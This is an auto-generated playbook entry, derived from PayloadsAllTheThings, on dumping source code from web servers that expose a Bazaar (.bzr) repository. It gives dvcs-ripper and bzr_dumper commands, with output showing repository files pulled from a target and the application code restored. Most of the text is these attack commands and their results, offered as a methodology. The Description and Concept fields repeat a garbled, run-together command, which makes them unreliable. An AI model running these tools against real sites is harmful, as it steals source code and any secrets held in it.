# Bazaar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-740420F2A3962DE2`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Insecure Source Code Management/Bazaar.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Source%20Code%20Management/Bazaar.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

kost/dvcs-ripper/rip-bzr.pl docker run --rm -it -v /path/to/host/work:/work:rw k0st/alpine-dvcs-ripper rip-bzr.pl -v -u

## Concept

kost/dvcs-ripper/rip-bzr.pl docker run --rm -it -v /path/to/host/work:/work:rw k0st/alpine-dvcs-ripper rip-bzr.pl -v -u

## Objective

Reproduce the documented solution for Bazaar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- bzr_dumper
- bzr_dumper (command 2)

## Tools

python, docker

## Phases

### exfiltration: bzr_dumper

SeahunOh/bzr_dumper

```bash
python3 dumper.py -u "http://127.0.0.1:5000/" -o source
Created a standalone tree (format: 2a)
[!] Target : http://127.0.0.1:5000/
[+] Start.
[+] GET repository/pack-names
[+] GET README
[+] GET checkout/dirstate
[+] GET checkout/views
[+] GET branch/branch.conf
[+] GET branch/format
[+] GET branch/last-revision
[+] GET branch/tag
[+] GET b'154411f0f33adc3ff8cfb3d34209cbd1'
[*] Finish
```

### exfiltration: bzr_dumper (command 2)

SeahunOh/bzr_dumper

```bash
bzr revert
 N  application.py
 N  database.py
 N  static/
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Insecure Source Code Management/Bazaar.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Source%20Code%20Management/Bazaar.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
